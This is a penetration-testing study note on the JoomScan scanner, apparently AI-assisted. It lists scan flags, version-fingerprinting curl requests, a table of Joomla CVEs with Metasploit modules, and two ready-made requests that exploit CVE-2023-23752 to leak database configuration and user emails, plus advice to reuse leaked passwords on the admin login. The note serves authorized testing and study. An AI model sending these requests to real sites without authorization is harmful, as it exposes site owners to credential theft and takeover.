# joomscan

**Tags:** #joomscan #Joomla #WebAppAttacks #Enumeration #CMS

OWASP JoomScan is a Perl scanner dedicated to Joomla. It fingerprints the core version, finds the admin page, checks `robots.txt`, backup, log and config leaks, detects some WAFs, and brute-forces component names. Use it for **enumeration**. Do **not** use it to decide whether a target is vulnerable: version 0.0.7 dates from September 2018 and its newest CVE is from 2017.

**Source:** https://github.com/OWASP/joomscan
**Install:** `sudo apt install joomscan`

> [!danger] **"Target Joomla core is not vulnerable" means nothing on Joomla 3.8 or later.** Lab: joomscan identified a mock site as **4.2.7** and then printed that line. 4.2.7 is vulnerable to CVE-2023-23752, which gives up the database credentials without a login. Take the version from joomscan and look up the CVEs yourself.

> [!note] **Lab-checked 2026-12-22** (joomscan 0.0.7-0kali2, nuclei 3.11.1) against a mock Joomla 4.2.7. The JCE exploit was not run; its details come from the Metasploit module's source. The 2026 core advisories come from Joomla's Security Centre.

---

## Usage

```bash
joomscan -u http://target.com                     # version, admin page, robots, backups, logs, config leaks
joomscan -u http://target.com -ec                 # + component brute force (1,218 names)
joomscan -u http://target.com --proxy http://127.0.0.1:8080 -r      # via Burp, random user-agent
joomscan -u http://target.com --cookie 'name=value' -a 'Mozilla/5.0' --timeout 20
```

There is no `--output` and no brute-force option. Reports are written automatically as `.txt` and `.html` to `/usr/share/joomscan/reports/<host>/`.

---

## Version → CVE workflow

```bash
# 1. Exact core version
curl -s http://target.com/administrator/manifests/files/joomla.xml | grep '<version>'
curl -s http://target.com/language/en-GB/en-GB.xml | grep '<version>'        # fallback

# 2. Exact component versions, for each component -ec found
curl -s http://target.com/administrator/components/com_jce/jce.xml | grep '<version>'

# 3. Joomla 4.0.0-4.2.7: unauthenticated config leak (CVE-2023-23752)
curl -s 'http://target.com/api/index.php/v1/config/application?public=true' | jq '.data[].attributes'
curl -s 'http://target.com/api/index.php/v1/users?public=true' | jq '.data[].attributes | {username,email}'

# 4. Wider template sweep, then exploit search
nuclei -u http://target.com -tags joomla
searchsploit joomla jce
```

### Worth checking first

| Target | Issue | Affected | Notes |
|---|---|---|---|
| **JCE editor** (`com_jce`) | CVE-2026-48907: unauthenticated profile import → PHP upload → RCE | JCE ≤ 2.9.99.4 | Extension, not core. MSF `exploit/multi/http/joomla_com_jce_unauth_file_upload_rce`, which has a `check` |
| Core | CVE-2023-23752: unauthenticated config and user disclosure | 4.0.0–4.2.7 | Try the leaked DB password on `/administrator/` too |
| Core | CVE-2026-123214: web installer usable without authentication | 4.0.0–5.4.10, 6.0.0–6.2.0 | Only if `/installation/` still exists. **Look, don't run it**: it rewrites the site's configuration |
| Core | CVE-2017-8917: `com_fields` SQL injection | 3.7.0 | MSF `exploit/unix/webapp/joomla_comfields_sqli_rce` |
| Core | CVE-2015-8562: PHP object injection RCE | 1.5.0–3.4.5 | MSF `exploit/multi/http/joomla_http_header_rce` |

Current releases as of 2026-12-22 are **6.2.2** and **5.4.12**, both security releases from 1 December 2026. Check newer advisories at https://developer.joomla.org/security-centre.html.

> [!note] **See also** — [[Class notes/HTB Academy/CPTS v2 (claude)/Attacking Common Applications#Joomla|Attacking Common Applications → Joomla]] (login brute force, admin → RCE through the template editor); [[Tools/Web/droopscan|droopscan]] for cross-CMS scanning; [[Tools/Web/joomlascan|JoomlaScan]] (older component brute-forcer).

---

*Created: 2026-07-30*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
